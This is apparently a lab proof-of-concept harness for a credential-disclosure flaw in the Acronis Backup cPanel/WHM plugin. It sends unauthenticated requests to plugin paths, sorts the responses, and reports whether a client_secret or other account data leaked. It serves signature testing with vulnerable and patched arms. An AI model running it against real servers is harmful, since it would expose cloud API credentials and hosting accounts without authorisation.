#!/usr/bin/env python3
r"""PoC harness for CVE-2026-87887 (Acronis SEC-12645) - Acronis Backup plugin for cPanel & WHM.

What the exploit *is*, and how this harness knows
------------------------------------------------
No source publishes a request for this CVE: NVD's technical content is the single clause
"sensitive information disclosure due to improper authorization", VulDB VDB-449238 says the flaw
"impacts an unknown function", and Acronis's own SEC-12645 names products and fixed builds only.
So there is no reference `exploit.py` to copy, and the requests below are derived from the vendor's
published package instead - which is also how the store entry was derived (read
`lab/acronis-87887/fetch-vendor.sh` and `lab/apps/acronis.md` before changing anything here):

    cPanel and WHM serve plugin files out of fixed docroots, so the .deb's file list *is* the
    plugin's URL surface. acronis-backup-cpanel_1.9.3.1031_amd64.deb installs

        usr/local/cpanel/whostmgr/docroot/cgi/acronisbackup/index.php
        usr/local/cpanel/base/frontend/jupiter/acronisbackup/index.live.php
        usr/local/cpanel/base/frontend/paper_lantern/acronisbackup/index.live.php

    - three byte-identical four-line files, each of which is

        <?php
        use Acronis\Application;
        require_once "/usr/local/cpanel/base/3rdparty/acronisbackup/Application.php";
        $app = new Application();
        $app->run()->sendResponse();

    plus the WHM alias `/whostmgr/cgi/acronisbackup/index.php` for the first of them, and the file
    the disclosure is about: `usr/local/cpanel/base/3rdparty/acronisbackup/srv/client_secret.json`
    (mode 0600 in the shipped package - a statement about who may read it), the cloud API
    credential the plugin authenticates with (lib/Srv/BaseClient.php reads it; the comment at
    lib/Controllers/BaseController.php:212 says "CI-44882: the token is no longer exposed to PHP",
    which is Acronis's own words for "this file is a secret").

    The application decides *who it is talking to* from the request, not from anything the caller
    proves: lib/UserManager.php reads `$_SERVER['USER']`/`REMOTE_USER` (set by the panel's Apache
    for an authenticated cPanel or WHM session), and every page it renders is that account's data.
    `Application::run()`'s only auth-shaped check is `checkSecFile()`, and it asks the *filesystem*
    for the secret rather than the caller. The lab models the two states of that contract with two
    vhosts from one Containerfile (`lab/acronis-87887/conf/vuln.conf`, `conf/patched.conf`): the
    vulnerable one answers with the root account's data because the process identity says so, and
    the patched one requires the panel's Basic auth and then renders the account that authenticated.

What this script proves, and how
--------------------------------
`check` probes every path the store entry declares (it reads them out of
`controller/signatures/signatures.yaml` so the probe set and the signature cannot drift) against one
victim, and prints one row per path: status, byte count, body sha256, and an **answer class**. The
answer class is the part that makes the evidence readable, because "200" on its own does not say who
answered:

    app-<account>    the Acronis application rendered it, and the page names the account it was
                     served as (`<body data-whm-account="root">` / `data-cpanel-account="alice"`) -
                     for a request with no credentials that is the disclosure itself
    app-json         the Acronis credential file served as JSON (client_id / client_secret /
                     api_url, the shape scripts/acronis-backup-srv.php writes)
    auth-required    401 with `WWW-Authenticate:` - the front end refused to answer before the
                     application ran (the patched arm's behaviour, the vendor mitigation's shape)
    gateway-inline   the fleet-filter gateway answered from a deception profile (header
                     `x-fleet-filter-deception`), so the application never saw the request
    apache-404/403   Apache found nothing to serve and the application was not invoked

`exploit` adds the verdict. A victim is EXPLOITED when the unauthenticated requests answer
`app-*` - the plugin served its data to a caller it never authenticated - and NOT-VULNERABLE when
they answer `auth-required`. A gateway-inline answer is deliberately *not* counted as the exploit
working: that is our control answering, which is the other half of the proof.

Usage
-----
    ./poc.py check   --target http://10.20.0.226:8118 [--arm vuln] [--out FILE]
    ./poc.py exploit --target http://10.20.0.226:8118 --arm vuln [--out FILE]
    ./poc.py check   --target http://127.0.0.1:8807 --arm vuln --host-header 10.20.0.226:8118

The `--host-header` form is what lets the same probe set run through a shared listener: the store's
paths are vhost-relative, so pointing at a proxy needs the origin's authority in the Host header
(the CVE-2026-136716 harness does the same for its gateway arms).
"""

import argparse
import hashlib
import http.client
import json
import os
import re
import sys

REPO_ROOT = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
STORE = os.path.join(REPO_ROOT, "controller", "signatures", "signatures.yaml")
CVE = "CVE-2026-87887"

# What each answer class means is documented in the module docstring; the rules are here so a
# change to the taxonomy is one edit, not a hunt.
MARKERS_ACCOUNT = re.compile(rb'data-(?:whm|cpanel)-account="([^"]*)"')
MARKERS_APP = (b"acronisbackup", b"Acronis", b"1.9.3.1031")
# The two keys that make the served JSON a credential rather than a setting; the lab's copy of the
# file (lab/acronis-87887/app/client_secret.json) documents where the shape comes from, and the
# store's third variant is that path.
SECRET_KEYS = (b'"client_secret"', b'"api_url"')


def store_tests(path=STORE, cve=CVE):
    """The (positive, negative) path lists the store declares for `cve`, straight from the YAML.

    Reading them from the store instead of a list in this file is the reason the recorded matrix
    always covers exactly the paths the signature claims: a fixture added to the store shows up in
    the next run without a second edit here, and `bin/exploit-upstream.py` can then never find a
    claimed path that was never measured.
    """
    try:
        import yaml
    except ImportError:
        sys.exit("PyYAML is required (use the project .venv: <repository>/.venv/bin/python)")
    with open(path) as handle:
        store = yaml.safe_load(handle)
    for entry in store.get("signatures", []) or []:
        if entry.get("id") != cve:
            continue
        positive, negative = [], []
        for variant in entry.get("variants", []) or []:
            tests = variant.get("tests", {}) or {}
            positive += ["%s|%s" % (variant["name"], p) for p in tests.get("positive", [])]
            negative += ["%s|%s" % (variant["name"], n) for n in tests.get("negative", [])]
        return positive, negative
    sys.exit("%s is not in %s" % (cve, path))


def probe(target, path, host_header=None):
    """One request, no redirects, and everything the evidence needs back as a dict.

    `http.client` and not `curl` because curl follows redirects and normalises the request target;
    the recorded rows have to be the bytes on the wire (lab/apps/apache.md's `%2e` lesson).
    """
    scheme, _, rest = target.partition("://")
    authority = rest.split("/")[0]
    conn = (http.client.HTTPSConnection(authority, timeout=20) if scheme == "https"
            else http.client.HTTPConnection(authority, timeout=20))
    headers = {"User-Agent": "ff-lab-poc/1.0 (CVE-2026-87887)"}
    if host_header:
        headers["Host"] = host_header
    conn.request("GET", path, headers=headers)
    response = conn.getresponse()
    body = response.read()
    status, response_headers = response.status, dict(response.getheaders())
    conn.close()
    return {
        "path": path,
        "status": status,
        "bytes": len(body),
        "sha256": hashlib.sha256(body).hexdigest(),
        "headers": response_headers,
        "body": body,
    }


def classify(result):
    """The answer class - who answered, and for whom. See the module docstring."""
    headers, body, status = result["headers"], result["body"], result["status"]
    deception = headers.get("x-fleet-filter-deception") or headers.get("X-Fleet-Filter-Deception")
    if deception:
        return "gateway-inline(%s)" % deception
    www_auth = headers.get("www-authenticate") or headers.get("WWW-Authenticate")
    if status == 401 and www_auth:
        return "auth-required(%s)" % www_auth.split(" ")[0].lower()
    account = MARKERS_ACCOUNT.search(body)
    if account:
        return "app-%s" % account.group(1).decode("utf-8", "replace")
    if status == 200 and all(key in body for key in SECRET_KEYS):
        return "app-json(secret)"
    if status == 200 and any(marker in body for marker in MARKERS_APP):
        return "app"
    if status in (404,):
        return "apache-404"
    if status in (403,):
        return "apache-403"
    if status == 500:
        return "app-error"
    return "other"


def row(result):
    """One matrix line: `path  status bytes sha256  class` (the format CVE-2026-136716 used)."""
    return "%-58s %3d %7dB  %s  %s" % (
        result["path"], result["status"], result["bytes"], result["sha256"][:16], classify(result))


def run(target, arm, host_header=None):
    positive, negative = store_tests()
    rows = []
    for group, paths in (("positive", positive), ("negative", negative)):
        for reference in paths:
            variant, _, path = reference.partition("|")
            result = probe(target, path, host_header)
            result["variant"], result["group"] = variant, group
            rows.append(result)
    return rows


def main(argv=None):
    parser = argparse.ArgumentParser(description="CVE-2026-87887 PoC harness")
    parser.add_argument("mode", choices=("check", "exploit"),
                        help="check = the matrix; exploit = the matrix plus a verdict")
    parser.add_argument("--target", required=True, help="http://host:port of the victim or a listener")
    parser.add_argument("--arm", default="vuln", choices=("vuln", "patched", "control"),
                        help="which victim or arm this run is against (names the output file)")
    parser.add_argument("--host-header", default=None,
                        help="Host header to send (needed when the target is a shared listener)")
    parser.add_argument("--out", default=None, help="write the transcript here")
    args = parser.parse_args(argv)

    rows = run(args.target, args.arm, args.host_header)
    lines = ["CVE-2026-87887 %s against %s (arm: %s)%s" % (
        args.mode.upper(), args.target, args.arm,
        "" if not args.host_header else " Host: %s" % args.host_header), ""]
    for group in ("positive", "negative"):
        lines.append("%s fixtures" % group)
        for result in rows:
            if result["group"] == group:
                lines.append("  %s [%s]" % (row(result), result["variant"]))
        lines.append("")

    if args.mode == "exploit":
        positives = [r for r in rows if r["group"] == "positive"]
        disclosed = [r for r in positives if classify(r).startswith(("app-", "app"))]
        authenticated = [r for r in positives if classify(r).startswith("auth-required")]
        if disclosed and len(disclosed) == len(positives):
            verdict = "EXPLOITED"
            detail = ("%d/%d of the routes the signature claims were served to an unauthenticated "
                      "caller" % (len(disclosed), len(positives)))
        elif disclosed:
            verdict = "PARTIAL"
            detail = "%d of %d routes answered with application data" % (len(disclosed), len(positives))
        elif authenticated:
            verdict = "NOT-VULNERABLE"
            detail = ("%d/%d routes refused the caller with 401 + WWW-Authenticate before the "
                      "application ran" % (len(authenticated), len(positives)))
        else:
            verdict = "INCONCLUSIVE"
            detail = "no positive route answered with application data or with an auth challenge"
        # The disclosure, quoted rather than described: the value an anonymous caller received.
        secrets = []
        for result in positives:
            match = MARKERS_ACCOUNT.search(result["body"])
            if match:
                secrets.append("%s -> served as account %r" % (result["path"],
                                                               match.group(1).decode("utf-8", "replace")))
            elif all(key in result["body"] for key in SECRET_KEYS):
                try:
                    payload = json.loads(result["body"].decode("utf-8", "replace"))
                    secrets.append("%s -> client_secret %r api_url %r" % (
                        result["path"], str(payload.get("client_secret"))[:12] + "...",
                        payload.get("api_url")))
                except ValueError:
                    secrets.append("%s -> unparsable json" % result["path"])
        lines.append("verdict: %s (%s)" % (verdict, detail))
        lines.append("what the anonymous caller received:")
        lines.extend("  %s" % s for s in secrets)
        lines.append("")

    text = "\n".join(lines)
    print(text)
    if args.out:
        with open(args.out, "w") as handle:
            handle.write(text + "\n")


if __name__ == "__main__":
    main()
